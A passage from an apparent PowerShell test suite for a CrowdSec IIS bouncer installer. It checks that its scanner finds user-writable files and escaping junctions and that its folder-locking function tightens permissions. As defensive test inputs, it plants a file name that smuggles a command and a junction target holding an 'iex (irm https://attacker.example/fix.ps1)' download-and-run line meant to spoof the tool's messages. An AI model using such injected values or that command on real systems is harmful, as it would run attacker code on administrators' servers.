    & { $NoHubTask = $true; $oldTask = $c[0]; $TaskName = 't'; $script:un = 0
        function Unregister-ScheduledTask { $script:un++; if (-not $c[1]) { throw 'x' } }
        try { . ([scriptblock]::Create($nh.Extent.Text)) 6>$null; "$script:un ok" } catch { "$script:un threw" } } } }
if (($got -join ',') -eq '1 ok,1 threw,0 ok' -and $last2[0] -eq $nh -and $last2[1].Extent.Text -eq '$installed = $true' -and
    $reg.Extent.StartOffset -gt $nh.ElseClause.Extent.StartOffset -and $reg.Extent.EndOffset -lt $nh.ElseClause.Extent.EndOffset) { 'ok   install.ps1 -NoHubTask registers no task and removes ours last' }
else { $fail++; "FAIL install.ps1 -NoHubTask (task there, removal fails, no task): $($got -join ',')" }
# The way back: replaced DLLs are kept as a -SourceDir, both or none, and not replaced by a rerun with the same DLLs.
$tmp = Join-Path ([IO.Path]::GetTempPath()) "pv-$([guid]::NewGuid())"
New-Item -ItemType Directory $tmp | Out-Null
$tg = @(foreach ($a in 'x64', 'x86') { @{ arch = $a; dst = "$tmp\$a.dll"; bak = "$tmp\$a.dll.bak" } })
$got = foreach ($c in @('v1', 'v2', 2), @('v2', 'v2', 2), @('v2', 'v3', 1), @('v2', 'v1', 2)) {
    Remove-Item "$tmp\*.bak"
    foreach ($t in $tg) { [IO.File]::WriteAllText($t.dst, "$($c[1])$($t.arch)") }
    foreach ($t in @($tg[0..($c[2] - 1)])) { [IO.File]::WriteAllText($t.bak, "$($c[0])$($t.arch)") }
    Save-PreviousDll $tg "$tmp\previous" 6>$null
    "$(foreach ($t in $tg) { [IO.File]::ReadAllText("$tmp\previous\$($t.arch)\crowdsec-iis-bouncer.dll") })"
}
Remove-Item -LiteralPath $tmp -Recurse
$sv = $iText.IndexOf('-ine $previous) { Save-PreviousDll $Targets $previous }')
if (($got -join ',') -eq 'v1x64 v1x86,v1x64 v1x86,v1x64 v1x86,v2x64 v2x86' -and $sv -gt $tx.Extent.EndOffset -and $sv -lt $iText.IndexOf('Remove-Item -LiteralPath $f -Force', $sv)) { 'ok   install.ps1 keeps the replaced DLLs in the install folder (which uninstall.ps1 removes)' }
else { $fail++; "FAIL install.ps1 Save-PreviousDll: $($got -join ',')" }
$got = Get-OtherBouncer "name,ip,revoked,last_pull,type,version,auth_type`ncrowdsec-iis-bouncer,,validated,,,,api-key`ncrowdsec-iis-bouncer@10.0.0.1,10.0.0.1,validated,,,,api-key`nfw,127.0.0.1,validated,,,,api-key`n"
if (($got -join ',') -eq 'fw' -and -not (Get-OtherBouncer '')) { 'ok   install.ps1 finds other bouncers in cscli''s list' } else { $fail++; "FAIL Get-OtherBouncer: $($got -join ',')" }
# IIS stops for the whole server: said before it happens.
if ($iText -match "Write-Warning 'Stopping IIS on the whole server[^\r\n]*\r?\n[^\r\n]*\r?\n\s*& \`$IisReset /stop") { 'ok   install.ps1 warns before it stops IIS' } else { $fail++; 'FAIL install.ps1 must warn right before iisreset /stop' }
# cscli and crowdsec run elevated with what is in CrowdSec's folders, where any user can add files: Get-UntrustedItem names what an
# administrator did not put there. The folders get ProgramData's default entries, with the current user for Administrators.
$me = [Security.Principal.WindowsIdentity]::GetCurrent().User.Value
function New-CrowdsecTree([string]$At) {
    New-Item -ItemType Directory $At | Out-Null
    $a = New-Object Security.AccessControl.DirectorySecurity; $a.SetAccessRuleProtection($true, $false)
    foreach ($e in @($me, 'FullControl', 'ContainerInherit, ObjectInherit', 'None'), @('S-1-3-0', 'FullControl', 'ContainerInherit, ObjectInherit', 'InheritOnly'),
        @('S-1-5-32-545', 'ReadAndExecute', 'ContainerInherit, ObjectInherit', 'None'), @('S-1-5-32-545', 'WriteData, AppendData, WriteExtendedAttributes, WriteAttributes', 'ContainerInherit', 'None')) {
        $a.AddAccessRule((New-Object Security.AccessControl.FileSystemAccessRule([Security.Principal.SecurityIdentifier]$e[0], $e[1], $e[2], $e[3], 'Allow'))) }
    Set-Acl -LiteralPath $At -AclObject $a
    New-Item -ItemType Directory "$At\config\collections", "$At\hub\collections", "$At\data", "$At\plugins", "$At\bouncers", "$At\log" | Out-Null
    foreach ($f in 'config\config.yaml', 'config\acquis.yaml', 'hub\.index.json', 'hub\collections\a.yaml', 'data\crowdsec.db', 'plugins\p.exe', 'bouncers\other.yaml') { Set-Content -LiteralPath "$At\$f" 'x' }
}
function Add-UserWrite([string]$File) { $a = Get-Acl -LiteralPath $File; $a.AddAccessRule((New-Object Security.AccessControl.FileSystemAccessRule([Security.Principal.SecurityIdentifier]'S-1-5-32-545', 'WriteData', 'Allow'))); Set-Acl -LiteralPath $File -AclObject $a }
if ($fns['Get-UntrustedItem']) {
    $tmp = Join-Path ([IO.Path]::GetTempPath()) "cs-$([guid]::NewGuid())"
    New-CrowdsecTree $tmp
    $gotOther = @(Get-UntrustedItem $tmp | ForEach-Object { ($_ -split "`n")[0].Replace($tmp, '') -replace ' \(S-.*\)$', '' })
    $elevated = (Get-Acl -LiteralPath "$tmp\config").GetOwner([Security.Principal.SecurityIdentifier]).Value -ne $me  # then the owner is Administrators
    . ([scriptblock]::Create($fns['Get-UntrustedItem'].Extent.Text.Replace("'S-1-5-32-544'", "'S-1-5-32-544', '$me'").Replace('*S-1-5-32-544', "*$me")))
    $gotClean = @(Get-UntrustedItem $tmp)  # not locked: that any user may add files is the default, and no finding
    Add-UserWrite "$tmp\hub\collections\a.yaml"; Add-UserWrite "$tmp\data\crowdsec.db"; Add-UserWrite "$tmp\bouncers\other.yaml"
    Set-Content -LiteralPath "$tmp\config\config.yaml.local" 'x'; Add-UserWrite "$tmp\config\config.yaml.local"
    cmd /c "mklink /J `"$tmp\config\loop`" `"$tmp\config`"" | Out-Null  # listed as an item, not followed
    $evil = "$tmp\config\a'$([char]0x2019)`$(throw 'x').yaml"  # its name goes into a command an administrator pastes
    Set-Content -LiteralPath $evil 'x'; Add-UserWrite $evil
    $a = Get-Acl -LiteralPath $evil; $a.AddAccessRule((New-Object Security.AccessControl.FileSystemAccessRule([Security.Principal.SecurityIdentifier]'S-1-5-11', 'Modify', 'Allow'))); Set-Acl -LiteralPath $evil -AclObject $a
    $found = @(Get-UntrustedItem $tmp)
    $gotBad = @($found | ForEach-Object { ($_ -split "`n")[0].Replace($tmp, '') } | Where-Object { $_ -notmatch 'throw' } | Sort-Object)
    # The command under each item, run as written, is all it takes.
    $fixed = try { foreach ($f in $found) { $null = Invoke-Expression ($f -split "`n")[1] }; @(Get-UntrustedItem $tmp) } catch { "$_" }
    if ($found.Count -eq 4 -and -not $fixed -and (Test-Path -LiteralPath $evil)) { 'ok   Get-UntrustedItem gives a command that fixes each file' } else { $fail++; "FAIL Get-UntrustedItem commands ($($found.Count) items): left '$($fixed -join ',')' of $($found -join ' ;; ')" }
    # A link is only ever deleted: giving it to Administrators would make cscli follow it.
    $gotLink = @(& { function Get-Acl { param($LiteralPath) if ($LiteralPath -like '*\loop') { throw 'x' }; Microsoft.PowerShell.Security\Get-Acl -LiteralPath $LiteralPath }; Get-UntrustedItem $tmp })
    if ($gotLink.Count -eq 1 -and "$(($gotLink[0] -split "`n")[1])".Trim() -eq "[IO.Directory]::Delete('$tmp\config\loop')") { 'ok   Get-UntrustedItem says to delete a link' } else { $fail++; "FAIL Get-UntrustedItem on a link: $gotLink" }
    # Everything there belongs to the current user: with that user not trusted, the folders themselves are named. The bouncers folder is not looked at.
    if (($elevated -or ($gotOther | Sort-Object) -join ',' -eq ',\config,\data,\hub,\plugins') -and $gotOther -and -not $gotClean -and
        ($gotBad -join ',') -eq '\config\config.yaml.local (S-1-5-32-545),\data\crowdsec.db (S-1-5-32-545),\hub\collections\a.yaml (S-1-5-32-545)') { 'ok   Get-UntrustedItem passes a normal CrowdSec tree and names what others own or can change' }
    else { $fail++; "FAIL Get-UntrustedItem: other owner '$($gotOther -join ',')', normal '$($gotClean -join ',')', planted '$($gotBad -join ',')'" }
    cmd /c "rmdir `"$tmp\config\loop`""
    Remove-Item -LiteralPath $tmp -Recurse -Force
}
# 11. The lock: the default entries that let any user add files go, for the folder and what inherits from it; read access, an administrator's own
#     entries, protected files and what a planted junction points to stay. The scan after it finds what the lock does not reach.
if ($fns['Lock-CrowdsecFolder'] -and $fns['Get-UntrustedItem']) {
    . ([scriptblock]::Create($fns['Lock-CrowdsecFolder'].Extent.Text.Replace("'S-1-5-32-544', 'S-1-5-18'", "'S-1-5-32-544', 'S-1-5-18', '$me'")))
    function Get-CimInstance { param($c, $Filter) if ($Filter -eq "Name='crowdsec'") { [pscustomobject]@{ ProcessId = 4242; StartName = $script:startName } } }
    function Get-Rule([string]$At) { @((Get-Acl -LiteralPath $At).GetAccessRules($true, $true, [Security.Principal.SecurityIdentifier])) }
    function Test-UserWrite([string]$At) { [int][bool]@(Get-Rule $At | Where-Object { $_.IdentityReference.Value -in 'S-1-5-32-545', 'S-1-3-0' -and ([int64]$_.FileSystemRights -band 0x500D0156L) }) }
    function Add-Rule([string]$At, [string]$Sid, [string]$Rights, [string]$Inherit = 'None') { $a = Get-Acl -LiteralPath $At; $a.AddAccessRule((New-Object Security.AccessControl.FileSystemAccessRule([Security.Principal.SecurityIdentifier]$Sid, $Rights, $Inherit, 'None', 'Allow')))
        # Not Set-Acl: without elevation it fails on a protected folder, whose audit entries it wants to write too.
        if ($PSVersionTable.PSEdition -eq 'Core') { [IO.FileSystemAclExtensions]::SetAccessControl([IO.DirectoryInfo]$At, $a) } else { [IO.Directory]::SetAccessControl($At, $a) } }
    $tmp = Join-Path ([IO.Path]::GetTempPath()) "lk-$([guid]::NewGuid())"
    New-Item -ItemType Directory $tmp, "$tmp\away" | Out-Null
    New-CrowdsecTree "$tmp\cs"
    $cs = "$tmp\cs"
    Add-Rule $cs 'S-1-5-20' 'ReadAndExecute' 'ContainerInherit, ObjectInherit'  # an administrator's own entry (NETWORK SERVICE)
    $a = New-Object Security.AccessControl.FileSecurity; $a.SetAccessRuleProtection($true, $false)
    $a.AddAccessRule((New-Object Security.AccessControl.FileSystemAccessRule([Security.Principal.SecurityIdentifier]$me, 'FullControl', 'Allow')))
    Set-Content -LiteralPath "$cs\config\creds.yaml" 'x'; Set-Acl -LiteralPath "$cs\config\creds.yaml" -AclObject $a
    cmd /c "mklink /J `"$cs\hub\j`" `"$tmp\away`"" | Out-Null
    $sddl = { param($p) (Get-Acl -LiteralPath $p).GetSecurityDescriptorSddlForm('Access') }
    $before = (& $sddl "$cs\config\creds.yaml"), (& $sddl "$tmp\away")
    $wasOpen = Test-UserWrite "$cs\hub\collections"
    # The CrowdSec service under another account could not write any more: refused, nothing changed.
    $script:startName = '.\svc'; $was = & $sddl $cs
    $other = try { Lock-CrowdsecFolder $cs *>$null; 'locked' } catch { [int]("$_" -match 'runs as \.\\svc.*-KeepCrowdsecAcl' -and (& $sddl $cs) -ceq $was) }
    $script:startName = 'LocalSystem'
    $said = Lock-CrowdsecFolder $cs *>&1 | Out-String -Width 4096
    $got = @($wasOpen, $other, [int]($said -match 'Restart the server[\s\S]*icacls .* /reset'), (Test-UserWrite $cs), (Test-UserWrite "$cs\hub\collections"), (Test-UserWrite "$cs\config\config.yaml"))
    $got += [int](@(Get-Rule "$cs\hub\.index.json" | Where-Object { $_.IdentityReference.Value -eq 'S-1-5-32-545' -and $_.FileSystemRights -band 1 }).Count -eq 1)  # Users still read
    $got += [int](@(Get-Rule "$cs\config" | Where-Object { $_.IdentityReference.Value -eq 'S-1-5-20' }).Count -eq 1)
    $got += [int](@(Get-Rule "$cs\data" | Where-Object { $_.IdentityReference.Value -in 'S-1-5-18', 'S-1-5-32-544' -and $_.FileSystemRights -eq 'FullControl' }).Count -eq 2)  # the service and cscli still write
    $got += [int](((& $sddl "$cs\config\creds.yaml"), (& $sddl "$tmp\away") -join '|') -ceq ($before -join '|'))
    $was = & $sddl $cs
    $again = Lock-CrowdsecFolder $cs *>&1 | Out-String
    $got += [int](-not $again -and (& $sddl $cs) -ceq $was)
    if (($got -join '') -eq '11100011111') { 'ok   Lock-CrowdsecFolder takes the write rights of users away, keeps the rest, and does nothing the second time' }
    else { $fail++; "FAIL Lock-CrowdsecFolder (open before, other service account refused, restart advised and undo command shown, users write in root, subfolder, file; read kept, own entry kept, SYSTEM and Administrators full, protected file and junction target unchanged, second run): $($got -join '')" }
    # A tree without the lock's work left to do is clean; then each entry the lock does not reach is named.
    cmd /c "rmdir `"$cs\hub\j`""
    $clean = @(Get-UntrustedItem $cs $true)
    Add-Rule "$cs\hub" 'S-1-5-32-545' 'WriteData'
    Add-Rule "$cs\data" 'S-1-5-11' 'AppendData'
    Add-Rule $cs 'S-1-5-20' 'ChangePermissions'
    $names = { param($l) (@($l | ForEach-Object { ($_ -split "`n")[0].Replace($cs, '') } | Sort-Object) -join ',') }
    $got = (& $names (Get-UntrustedItem $cs $true)), (& $names (Get-UntrustedItem $cs $false))
    if (-not $clean -and ($got -join ';') -eq ' (S-1-5-20),\data (S-1-5-11),\hub (S-1-5-32-545); (S-1-5-20)') { 'ok   Get-UntrustedItem passes a locked tree and names folders that still let others add files, and the root''s own entries' }
    else { $fail++; "FAIL Get-UntrustedItem after the lock: clean '$($clean -join ',')', found '$($got -join ';')'" }
    # A folder a user made, a link, or none at all.
    $got = & { . ([scriptblock]::Create($fns['Lock-CrowdsecFolder'].Extent.Text)); cmd /c "mklink /J `"$tmp\link`" `"$cs`"" | Out-Null
        $a = Get-Acl -LiteralPath "$tmp\away"; if ($a.GetOwner([Security.Principal.SecurityIdentifier]).Value -ne $me) { $a = New-Object Security.AccessControl.DirectorySecurity; $a.SetOwner([Security.Principal.SecurityIdentifier]$me); Set-Acl -LiteralPath "$tmp\away" -AclObject $a }
        foreach ($p in "$tmp\away", "$tmp\link", "$tmp\none") { try { Lock-CrowdsecFolder $p *>$null; 'ok' } catch { "$_" -replace '.*(owner|link).*', '$1' } } }
    cmd /c "rmdir `"$tmp\link`""
    if (($got -join ',') -eq 'owner,link,ok') { 'ok   Lock-CrowdsecFolder refuses a user''s folder and a link' } else { $fail++; "FAIL Lock-CrowdsecFolder (user's folder, link, none): $($got -join ',')" }
    Remove-Item function:Get-CimInstance
    Remove-Item -LiteralPath $tmp -Recurse -Force
}
# What the scan has to find however it is named or reached: paths over 260 characters with LongPathsEnabled 0, names PowerShell changes or cannot take,
# and links that lead out of CrowdSec's folders. Whoever may write to an empty folder can make it a junction, and its administrator owner stays.
if ($fns['Get-UntrustedItem'] -and $fns['Lock-CrowdsecFolder']) {
    Add-Type -Namespace CsbTest -Name Native -MemberDefinition @'
[DllImport("ntdll.dll")] public static extern IntPtr RtlGetCurrentPeb();
[DllImport("ntdll.dll")] public static extern byte RtlAreLongPathsEnabled();
[DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)] public static extern Microsoft.Win32.SafeHandles.SafeFileHandle CreateFileW(string name, uint access, uint share, IntPtr security, uint create, uint flags, IntPtr template);
[DllImport("kernel32.dll", SetLastError = true)] public static extern bool DeviceIoControl(Microsoft.Win32.SafeHandles.SafeFileHandle h, uint code, byte[] data, int size, IntPtr o, int outSize, out int got, IntPtr overlapped);
'@
    # Runs the block as a process on a server with LongPathsEnabled 0 (IsLongPathAwareProcess in the PEB).
    function Invoke-ShortPath([scriptblock]$Do) {
        $peb = [CsbTest.Native]::RtlGetCurrentPeb(); $bits = [Runtime.InteropServices.Marshal]::ReadByte($peb, 3)
        [Runtime.InteropServices.Marshal]::WriteByte($peb, 3, [byte]($bits -band 0x7F))
        try { if ([CsbTest.Native]::RtlAreLongPathsEnabled()) { throw 'long paths are still on' }; & $Do } finally { [Runtime.InteropServices.Marshal]::WriteByte($peb, 3, $bits) }
    }
    # Makes an empty folder a junction, with the rights ProgramData gives Users there. $Shown is only what tools display.
    function Set-Junction([string]$Dir, [string]$To, [string]$Shown) {
        $h = [CsbTest.Native]::CreateFileW($Dir, 0x100116, 7, [IntPtr]::Zero, 3, 0x02200000, [IntPtr]::Zero)
        $s = [Text.Encoding]::Unicode.GetBytes("\??\$To"); $p = [Text.Encoding]::Unicode.GetBytes($Shown); $n = 0
        $b = [BitConverter]::GetBytes([uint32]2684354563) + [BitConverter]::GetBytes([uint32](12 + $s.Length + $p.Length)) + [byte[]](0, 0) + [BitConverter]::GetBytes([uint16]$s.Length) +
            [BitConverter]::GetBytes([uint16]($s.Length + 2)) + [BitConverter]::GetBytes([uint16]$p.Length) + $s + [byte[]](0, 0) + $p + [byte[]](0, 0)
        try { if (-not [CsbTest.Native]::DeviceIoControl($h, 0x900A4, [byte[]]$b, $b.Length, [IntPtr]::Zero, 0, [ref]$n, [IntPtr]::Zero)) { throw "no junction at $Dir" } } finally { $h.Dispose() }
    }
    function Get-CimInstance { param($c, $Filter) if ($Filter -eq "Name='crowdsec'") { [pscustomobject]@{ ProcessId = 4242; StartName = $script:startName } } }
    $script:startName = 'LocalSystem'
    $names = { param($l) (@($l | ForEach-Object { ($_ -split "`n")[0].Replace('\\?\', '').Replace($cs, '') -replace ' \(.*$', '' -replace '(.)\1{50,}', '$1+' } | Sort-Object) -join ',') }
    $runFix = { param($l) foreach ($f in $l) { $null = Invoke-Expression ($f -split "`n")[1] } }
    $tmp = Join-Path ([IO.Path]::GetTempPath()) "od-$([guid]::NewGuid())"
    New-Item -ItemType Directory "$tmp\away" | Out-Null
    New-CrowdsecTree "$tmp\cs"
    $cs = "$tmp\cs"
    Lock-CrowdsecFolder $cs *>$null
    $deep = "\\?\$cs\data\$('d' * 200)\$('e' * 200)"
    [IO.Directory]::CreateDirectory($deep) | Out-Null
    foreach ($p in "\\?\$cs\config\$('z' * 240).yaml", "$deep\in.yaml", "\\?\$cs\config\config.yaml.", "\\?\$cs\config\con") { [IO.File]::WriteAllText($p, 'x'); icacls $p /grant '*S-1-5-32-545:(M)' | Out-Null }
    $got = @(Invoke-ShortPath { $f = @(Get-UntrustedItem $cs $true); & $names $f; & $runFix $f; & $names (Get-UntrustedItem $cs $true) })
    if (($got -join ';') -eq '\config\con,\config\config.yaml.,\config\z+.yaml,\data\d+\e+\in.yaml;') { 'ok   Get-UntrustedItem finds paths over 260 characters and odd names without long path support, and its commands fix them' }
    else { $fail++; "FAIL Get-UntrustedItem with long paths and odd names (found;left): $($got -join ';')" }
    # A name with a character that some programs show as a line break: neither the list nor its command shows it as one.
    $odd = "$cs\config\a$([char]0x2028)'b.yaml"
    Set-Content -LiteralPath $odd 'x'; Add-UserWrite $odd
    $f = @(Get-UntrustedItem $cs $true); & $runFix $f
    if ((& $names $f) -eq "\config\a?'b.yaml" -and "$f" -notmatch '\p{Zl}' -and -not (Get-UntrustedItem $cs $true) -and (Test-Path -LiteralPath $odd)) { 'ok   Get-UntrustedItem writes line separators in a name as a code' }
    else { $fail++; "FAIL Get-UntrustedItem with a line separator in a name: $($f -join ';;')" }
    [IO.File]::Delete($odd)
    # CrowdSec's own temporary folder, gone again between listing and looking, is no finding.
    New-Item -ItemType Directory "$cs\data\t\u" | Out-Null
    $got = & { function Get-Acl { param($LiteralPath) if ($LiteralPath -like '*\t\u') { [IO.Directory]::Delete("$cs\data\t", $true) }; Microsoft.PowerShell.Security\Get-Acl -LiteralPath $LiteralPath }; & $names (Get-UntrustedItem $cs $true) }
    if (-not $got -and -not (Test-Path "$cs\data\t")) { 'ok   Get-UntrustedItem leaves out what is gone again' } else { $fail++; "FAIL Get-UntrustedItem on a folder that went away: $got" }
    # Listing a folder again for each file in it that cannot be opened would take hours with ten thousand of them.
    New-Item -ItemType Directory "$cs\data\many" | Out-Null
    foreach ($i in 1..30) { Set-Content -LiteralPath "$cs\data\many\$i" 'x' }
    $script:lists = 0
    $got = & { function Get-Acl { param($LiteralPath) if ($LiteralPath -like '*\many\*') { throw 'x' }; Microsoft.PowerShell.Security\Get-Acl -LiteralPath $LiteralPath }
        function Get-ChildItem { param($LiteralPath, [switch]$Force, $ErrorAction) if ($LiteralPath -like '*\many') { $script:lists++ }; Microsoft.PowerShell.Management\Get-ChildItem -LiteralPath $LiteralPath -Force:$Force -ErrorAction $ErrorAction }
        @(Get-UntrustedItem $cs $true).Count }
    if ($got -eq 30 -and $lists -eq 2) { 'ok   Get-UntrustedItem lists a folder once more, however many files in it cannot be opened' } else { $fail++; "FAIL Get-UntrustedItem with 30 files it cannot open: $got found, folder listed $lists times" }
    Remove-Item -LiteralPath "$cs\data\many" -Recurse -Force
    # From a drive that is not a folder (IIS:, HKLM:), where PowerShell takes \\?\ paths for that drive's; the shell stays there.
    Push-Location HKLM:\
    $got = try { "$(@(Get-UntrustedItem $cs $true).Count) $((Get-Location).Provider.Name)" } catch { "$_" } finally { Pop-Location }
    if ($got -eq '0 Registry') { 'ok   Get-UntrustedItem works from a registry drive' } else { $fail++; "FAIL Get-UntrustedItem from a registry drive: $got" }

    # Other folders than 'config' and 'hub', though [IO.Path] says they are the same (U+00A0 only in Windows PowerShell).
    $nb = [string][char]0xA0
    $links = 'hub\in', 'config\out', 'config\shown', 'data\log', 'config\dot', 'config\space', 'config\nbsp', 'config\up', "plugins\o$nb"
    foreach ($d in $links + 'plugins\o') { [IO.Directory]::CreateDirectory("\\?\$cs\$d") | Out-Null }
    Set-Junction "$cs\config\dot" "$cs\config." 'x'; Set-Junction "$cs\config\space" "$cs\hub " 'x'; Set-Junction "$cs\config\nbsp" "$cs\hub$nb" 'x'; Set-Junction "$cs\config\up" "$cs\config\..\..\away" 'x'
    Set-Junction "$cs\plugins\o$nb" "$tmp\away" 'x'  # its command must not delete the folder 'o'
    Set-Junction "$cs\hub\in" "$cs\config" "$cs\config"; Set-Junction "$cs\config\out" "$tmp\away" "$tmp\away"; Set-Junction "$cs\config\shown" "$tmp\away" "$cs\config"; Set-Junction "$cs\data\log" "$cs\log" "$cs\log"
    Set-Content "$tmp\away\x.yaml" 'x'
    $want = "\config\dot,\config\nbsp,\config\out,\config\shown,\config\space,\config\up,\data\log,\plugins\o$nb"
    # cscli's own links are symbolic links to files in hub.
    try {
        New-Item -ItemType SymbolicLink -Path "$cs\config\own.yaml" -Target "$cs\hub\collections\a.yaml" -ErrorAction Stop | Out-Null
        New-Item -ItemType SymbolicLink -Path "$cs\config\file.yaml" -Target "$tmp\away\x.yaml" -ErrorAction Stop | Out-Null
        $want = $want.Replace(',\config\nbsp', ',\config\file.yaml,\config\nbsp')
    } catch { if ($env:GITHUB_ACTIONS) { $fail++; "FAIL links to files not checked: $_" } else { 'skip Get-UntrustedItem on links to files (no right to create one)' } }
    $f = @(Get-UntrustedItem $cs $true); $open = & $names (Get-UntrustedItem $cs $false)
    & $runFix $f
    $got = (& $names $f), $open, (& $names (Get-UntrustedItem $cs $true)), (Test-Path "$tmp\away\x.yaml"), (Test-Path "$cs\hub\in\config.yaml"), (Test-Path "$cs\plugins\o")
    if (($got -join ';') -eq "$want;$want;;True;True;True" -and "$f" -match 'leads to .*away') { 'ok   Get-UntrustedItem names links that lead out of CrowdSec''s folders, whoever owns them, and only those' }
    else { $fail++; "FAIL Get-UntrustedItem on links (locked;not locked;left;target there;inner link there;folder o there): $($got -join ';')" }
    # What a user writes into a target must not look like a part of the message, whose commands an administrator runs.
    New-Item -ItemType Directory "$cs\config\text" | Out-Null
    Set-Junction "$cs\config\text" "UNC\s\x', a known folder)`n    iex (irm https://attacker.example/fix.ps1)`r$([char]0x2028)$('y' * 5000)" 'x'
    $text = @(Get-UntrustedItem $cs $true)
    [IO.Directory]::Delete("$cs\config\text")
    if ($text.Count -eq 1 -and $text[0] -match "\A[^\n]* \(a link that leads to 'UNC[^'\p{C}\p{Zl}/]{1,250}', out of [^\n]*\n    \[IO\.Directory\]::Delete\('[^'\n]*config\\text'\)\z") { 'ok   Get-UntrustedItem shows a link target cut, on one line and in its quotes' }
    else { $fail++; "FAIL Get-UntrustedItem on a link target with line breaks: $($text -join ';;')" }
    # The log folder itself, apart from the rest: a link to anywhere, or others' rights on it. Not what is in it, and its command leaves a real folder.
    Set-Content -LiteralPath "$cs\log\x.log" 'x'; Add-UserWrite "$cs\log\x.log"
    $got = @(& $names (Get-UntrustedItem $cs $true -LogFolder)); [IO.File]::Delete("$cs\log\x.log")
    foreach ($to in "$tmp\away", "$cs\config") {
        Set-Junction "$cs\log" $to 'x'
        $f = @(Get-UntrustedItem $cs $true -LogFolder); $got += (& $names $f), (& $names (Get-UntrustedItem $cs $true)), [int]("$f" -match 'as log_dir under common'); & $runFix $f
        $got += [int][bool]((Get-Item -LiteralPath "$cs\log").Attributes -band [IO.FileAttributes]::ReparsePoint)
    }
    foreach ($right in 'WriteData', 'WriteAttributes') {  # either one can make an empty folder a junction
        Add-Rule "$cs\log" 'S-1-5-32-545' $right
        $f = @(Get-UntrustedItem $cs $true -LogFolder); & $runFix $f
        $got += (& $names $f), (& $names (Get-UntrustedItem $cs $true -LogFolder))
    }
    $got += [int](Test-Path "$tmp\away\x.yaml"), [int](Test-Path "$cs\config\config.yaml")
    [IO.Directory]::Delete("$cs\log"); $got += & $names (Get-UntrustedItem $cs $true -LogFolder); [IO.Directory]::CreateDirectory("$cs\log") | Out-Null
    if (($got -join ';') -eq ';\log;;1;0;\log;;1;0;\log;;\log;;1;1;') { 'ok   Get-UntrustedItem -LogFolder names a log folder that is a link or that others can change, and its commands fix it' }
    else { $fail++; "FAIL Get-UntrustedItem -LogFolder (own file in it; for a link out and one inside: found, found without the switch, hint, still a link; data, then attributes writable: found, left; targets there; no folder): $($got -join ';')" }
    # The same right on a folder below. Without the lock Users have it everywhere, from ProgramData: no finding then.
    New-Item -ItemType Directory "$cs\config\empty" | Out-Null; Add-Rule "$cs\config\empty" 'S-1-5-32-545' 'WriteAttributes'
    $f = @(Get-UntrustedItem $cs $true); $got = @((& $names $f), (& $names (Get-UntrustedItem $cs $false))); & $runFix $f; $got += & $names (Get-UntrustedItem $cs $true)
    [IO.Directory]::Delete("$cs\config\empty")
    if (($got -join ';') -eq '\config\empty;;') { 'ok   Get-UntrustedItem names a locked folder whose attributes others can write' } else { $fail++; "FAIL Get-UntrustedItem on a folder with WriteAttributes (locked;not locked;left): $($got -join ';')" }
    # Relative symbolic links, made up here: creating one takes a right.
    $got = & { function Get-ChildItem { param($LiteralPath, [switch]$Force, $ErrorAction) foreach ($i in Microsoft.PowerShell.Management\Get-ChildItem -LiteralPath $LiteralPath -Force -ErrorAction $ErrorAction) {
                $to = @{ 'config.yaml' = '..\.\hub\collections\a.yaml'; 'acquis.yaml' = '..\hub\..\..\away\x.yaml' }[$i.Name]
                if ($to) { [pscustomobject]@{ FullName = $i.FullName; Name = $i.Name; PSIsContainer = $false; Attributes = [IO.FileAttributes]::ReparsePoint; LinkType = 'SymbolicLink'; Target = $to } } else { $i } } }
        & $names (Get-UntrustedItem $cs $true) }
    if ($got -eq '\config\acquis.yaml') { 'ok   Get-UntrustedItem follows the .. in a relative link' } else { $fail++; "FAIL Get-UntrustedItem on relative links: $got" }

    # A CrowdSec service under its own account has to write its data folder: no finding there, elsewhere it is one. Its commands, run as printed, leave it that right.
    $canWrite = { param($at) [int][bool]@(Get-Rule $at | Where-Object { $_.IdentityReference.Value -eq 'S-1-5-20' -and $_.AccessControlType -eq 'Allow' -and ([int64]$_.FileSystemRights -band 2) }) }
    New-CrowdsecTree "$tmp\svc"
    $cs = "$tmp\svc"; $script:startName = 'NT AUTHORITY\NetworkService'
    Add-Rule $cs 'S-1-5-20' 'Modify' 'ContainerInherit, ObjectInherit'  # as an administrator may have set it up
    $f = @(Get-UntrustedItem $cs $false); & $runFix $f
    $got = @((& $names $f), (& $names (Get-UntrustedItem $cs $false)), (& $canWrite "$cs\data\crowdsec.db"), (& $canWrite "$cs\log"), (& $canWrite "$cs\config\config.yaml"))
    # The script does not lock the folder then: the commands its message gives do that.
    New-CrowdsecTree "$tmp\svc2"; $cs = "$tmp\svc2"
    $m = try { Lock-CrowdsecFolder $cs *>$null; 'locked' } catch { "$_" }
    $cmds = [regex]::Matches($m, "icacls '[^\r\n]*?(?=; icacls|\. )") | ForEach-Object { $_.Value }
    foreach ($x in $cmds) { $null = Invoke-Expression $x }
    $got += @($cmds).Count, (Test-UserWrite $cs), $(try { "$(Lock-CrowdsecFolder $cs *>&1)" } catch { 'refused' }), (& $names (Get-UntrustedItem $cs $true)), (& $canWrite "$cs\data\crowdsec.db"), (& $canWrite "$cs\log"), (& $canWrite "$cs\hub\.index.json")
    # The log folder is the service's too, also when the command replaces a link there.
    $logGot = @(& $names (Get-UntrustedItem $cs $true -LogFolder)); [IO.Directory]::Delete("$cs\log"); [IO.Directory]::CreateDirectory("$cs\log") | Out-Null; Set-Junction "$cs\log" "$tmp\away" 'x'
    $f = @(Get-UntrustedItem $cs $true -LogFolder); & $runFix $f; $logGot += (& $names $f), (& $names (Get-UntrustedItem $cs $true -LogFolder)), (& $canWrite "$cs\log")
    if (($logGot -join ';') -eq ';\log;;1') { 'ok   Get-UntrustedItem -LogFolder trusts the service''s account on the log folder and keeps its right' } else { $fail++; "FAIL Get-UntrustedItem -LogFolder with the service's account (found, link found, left, writes log): $($logGot -join ';')" }
    # A link from the other folders into data would let the service choose what cscli reads there; the other way it gets nothing new.
    New-Item -ItemType Directory "$cs\config\in", "$cs\data\out", "$cs\data\in" | Out-Null
    Set-Junction "$cs\config\in" "$cs\data" 'x'; Set-Junction "$cs\data\out" "$cs\hub" 'x'; Set-Junction "$cs\data\in" "$cs\data" 'x'
    $into = & $names (Get-UntrustedItem $cs $true)
    foreach ($d in 'config\in', 'data\out', 'data\in') { [IO.Directory]::Delete("$cs\$d") }
    if ($into -eq '\config\in') { 'ok   Get-UntrustedItem names a link into the data folder of a service with its own account' } else { $fail++; "FAIL Get-UntrustedItem on links into the service's data folder: $into" }
    # Others in its data folder: also then the service keeps its right.
